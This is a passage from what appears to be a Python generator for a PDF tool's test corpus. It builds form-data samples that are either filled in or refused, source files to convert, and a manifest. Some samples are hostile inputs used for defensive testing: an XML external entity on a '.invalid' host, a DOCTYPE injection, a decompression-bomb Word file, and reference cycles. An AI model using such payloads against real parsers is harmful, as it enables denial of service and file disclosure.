         XFDF_NAME, rest='<ids original="00" modified="01"/>\n<annots><text page="0" rect="0,0,9,9">'
                         "<contents>Not imported</contents></text></annots>\n"),
     "XFDF with annotations and identifiers besides its field: only the field is read."),
    ("form-data/original-names.xml", None,
     lambda: xml_data_file(
         f"\n<name>New name</name>\n<{FORM_DATA_PERSON}>\n<姓名>陳小華</姓名>\n"
         '<_1st_addr xfdf:original="1st addr/zip">100</_1st_addr>\n'
         f"</{FORM_DATA_PERSON}>\n"),
     "XML as Acrobat's Export Data writes it, with a field name kept in an attribute."),
    ("form-data/unix-lines.csv", None,
     lambda: "name,country,\"notes\"\nNew name,JP,\"one\ntwo, \"\"three\"\"\"\n".encode("utf-8"),
     "CSV without a byte order mark, with line feeds only and a quoted cell of two lines."),
    ("form-data/doctype.xfdf", "docTypeForbidden",
     lambda: xfdf_file(XFDF_NAME, head=DOCTYPE), "XFDF with a document type declaration."),
    ("form-data/external-entity.xml", "docTypeForbidden",
     lambda: xml_data_file("<name>&remote;</name>", head=EXTERNAL_ENTITY),
     "XML whose value is an external entity on a `.invalid` host."),
    ("form-data/unknown-entity.xfdf", "entityForbidden",
     lambda: xfdf_file('<field name="name"><value>&remote;</value></field>'),
     "XFDF whose value names an entity that is not one of the five of XML."),
    ("form-data/utf-16.xfdf", "unsupportedEncoding",
     lambda: b"\xff\xfe" + xfdf_file(XFDF_NAME).decode("utf-8").encode("utf-16-le"),
     "XFDF in UTF-16."),
    ("form-data/big5.csv", "unsupportedEncoding",
     lambda: "name\r\n陳小華\r\n".encode("big5"), "CSV in Big5."),
    ("form-data/deep.xfdf", "depthExceeded",
     lambda: xfdf_file('<field name="a">' * 31 + "</field>" * 31),
     "XFDF with 33 elements inside one another."),
    ("form-data/deep.fdf", "depthExceeded",
     lambda: fdf_file("[" * 30 + "]" * 30), "FDF with 33 dictionaries and arrays inside one another."),
    ("form-data/unclosed.xfdf", "malformed",
     lambda: xfdf_file('<field name="name"><value>New name</field>'), "XFDF that is not well-formed."),
    ("form-data/not-form-data.xml", "notFormData",
     lambda: b"<html><name>New name</name></html>\n", "XML that is something else."),
    ("form-data/not-fdf.fdf", "notFormData",
     lambda: fdf_file(FDF_NAME).replace(b"%FDF-1.2", b"%PDF-1.2"), "A PDF header in an FDF file."),
    ("form-data/stream.fdf", "streamForbidden",
     lambda: fdf_file(FDF_NAME, more="2 0 obj\n<< /Length 3 >>\nstream\nabc\nendstream\nendobj\n"),
     "FDF with a stream no field uses."),
    ("form-data/encrypted.fdf", "encrypted",
     lambda: fdf_file(FDF_NAME, trailer="/Encrypt << /Filter /Standard >> "), "FDF that says it is encrypted."),
    ("form-data/kids-cycle.fdf", "brokenReference",
     lambda: fdf_file("2 0 R", more="2 0 obj\n<< /T (a) /Kids [ 2 0 R ] >>\nendobj\n"),
     "FDF whose field is inside itself."),
    ("form-data/reference-cycle.fdf", "brokenReference",
     lambda: fdf_file("<< /T (name) /V 2 0 R >>", more="2 0 obj\n3 0 R\nendobj\n3 0 obj\n2 0 R\nendobj\n"),
     "FDF whose value is a reference to a reference to itself."),
    ("form-data/missing-object.fdf", "brokenReference",
     lambda: fdf_file("<< /T (name) /V 9 0 R >>"), "FDF whose value is an object the file does not have."),
    ("form-data/two-rows.csv", "notOneRow",
     lambda: b"name,country\r\nA,JP\r\nB,TW\r\n", "CSV with two rows of values."),
    ("form-data/uneven.csv", "unevenRows",
     lambda: b"name,country\r\nA\r\n", "CSV with fewer values than names."),
    ("form-data/twice.csv", "duplicateField",
     lambda: b"name,name\r\nA,B\r\n", "CSV that names a field twice."),
    ("form-data/stray-quote.csv", "malformed",
     lambda: b'name\r\nA "quoted" word\r\n', "CSV with quotes inside a cell that has none around it."),
]


# Files to make a PDF of, not PDFs: listed under "sources" in the manifest.
SOURCE_SAMPLES = [
    ("sources/text.txt", source_text,
     "A UTF-8 text with Chinese.", "Becomes pages of text with a margin (B3-03)."),
    ("sources/web-page.html", source_html,
     "A web page that links a stylesheet, a script, a picture and a frame on `.invalid` hosts and a local "
     "file, has a script of its own and a background picture from a local file.",
     "Becomes pages of its text: nothing is run, nothing is fetched, no file is read (B3-03)."),
    ("sources/picture.svg", source_svg, "An SVG picture with a rectangle and a line of text.",
     "Becomes a page with the text (B3-03)."),
    ("sources/book.epub", source_epub, f"An EPUB of one chapter, whose metadata names '{PRIVATE_AUTHOR_NAME}'.",
     "Becomes pages of the chapter without the author (B3-03)."),
    ("sources/page.xps", source_xps, "An XPS file of one page (816 x 1056 units) with a red rectangle.",
     "Becomes one Letter page (B3-03)."),
    ("sources/letter.docx", source_docx,
     f"A Word file of two paragraphs whose properties name '{PRIVATE_AUTHOR_NAME}' and a title.",
     "Becomes pages of text without the author or the title; experimental (B3-03)."),
    ("sources/bomb-declared-size.docx", source_docx_bomb,
     "A Word file whose text part says it is 3.5 GiB unpacked and is a few hundred bytes.",
     "Never makes the worker use more memory than its limit: an error, or the few words it has "
     "(B3-03)."),
    ("sources/sheet.xlsx", source_xlsx, "An Excel file of one sheet: a text and a number.",
     "Becomes a page with both; experimental (B3-03)."),
    ("sources/slides.pptx", source_pptx, "A PowerPoint file of one slide with a title.",
     "Becomes a page with the title; experimental (B3-03)."),
]


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--large", action="store_true", help="also generate the on-demand files")
    args = parser.parse_args()
    check_aes()
    check_pkcs12_kdf()

    manifest = {
        "version": 1,
        "generator": "tests/corpus/generate.py",
        "note": "Generated file; run `python tests/corpus/generate.py`. Descriptions in README.md.",
        "files": [],
    }
    for sample in SAMPLES:
        data = sample.build()
        if data != sample.build():
            raise AssertionError(f"{sample.path} is not deterministic")
        if sample.path.startswith("benign/") or sample.path.startswith("malicious/"):
            check_structure(data)
        target = ROOT / sample.path
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_bytes(data)
        manifest["files"].append({
            "path": sample.path,
            "category": sample.path.split("/")[0],
            "purpose": sample.purpose,
            "expected": sample.expected,
            "pages": sample.pages,
            "findings": sample.findings,
            "text": sample.text,
            "bytes": len(data),
            "sha256": hashlib.sha256(data).hexdigest(),
        })
    manifest["images"] = []
    for path, build, purpose, expected in IMAGE_SAMPLES:
        data = build()
        if data != build():
            raise AssertionError(f"{path} is not deterministic")
        target = ROOT / path
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_bytes(data)
        manifest["images"].append({
            "path": path,
            "category": "images",
            "purpose": purpose,
            "expected": expected,
            "bytes": len(data),
            "sha256": hashlib.sha256(data).hexdigest(),
        })
    manifest["sources"] = []
    for path, build, purpose, expected in SOURCE_SAMPLES:
        data = build()
        if data != build():
            raise AssertionError(f"{path} is not deterministic")
        target = ROOT / path
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_bytes(data)
        manifest["sources"].append({
            "path": path,
            "category": "sources",
            "purpose": purpose,
            "expected": expected,
            "bytes": len(data),
            "sha256": hashlib.sha256(data).hexdigest(),
        })
    manifest["formData"] = []
    for path, refused, build, purpose in FORM_DATA_SAMPLES:
        data = build()
        if data != build():
            raise AssertionError(f"{path} is not deterministic")
        target = ROOT / path
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_bytes(data)
        manifest["formData"].append({
            "path": path,
            "category": "form-data",
            "purpose": purpose,
            "expected": f"Refused as a whole: {refused} (#905)." if refused else "Fills in its fields (#905).",
            "refused": refused,
            "bytes": len(data),
            "sha256": hashlib.sha256(data).hexdigest(),
        })
    manifest["certificates"] = []
    for path, build, purpose, expected in CERTIFICATE_SAMPLES:
        data = build()
        if data != build():
            raise AssertionError(f"{path} is not deterministic")
        target = ROOT / path
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_bytes(data)
        manifest["certificates"].append({
            "path": path,
            "category": "certificates",
            "purpose": purpose,
            "expected": expected,
            "bytes": len(data),
            "sha256": hashlib.sha256(data).hexdigest(),
        })
    for path, _, purpose, expected, pages in ON_DEMAND:
        manifest["files"].append({
            "path": path,
            "category": "large",
            "purpose": purpose,
            "expected": expected,
            "pages": pages,
            "findings": [],
            "text": [],
            "onDemand": True,
        })

    with open(ROOT / "manifest.json", "w", encoding="utf-8", newline="\n") as handle:
        json.dump(manifest, handle, ensure_ascii=False, indent=2)
        handle.write("\n")

    if args.large:
        LARGE_OUTPUT.mkdir(parents=True, exist_ok=True)
        for path, build, *_ in ON_DEMAND:
            print(f"generating {path} ...", file=sys.stderr)
            build(ROOT / path)

    print(f"wrote {len(SAMPLES)} samples and manifest.json", file=sys.stderr)
    return 0


if __name__ == "__main__":
    sys.exit(main())
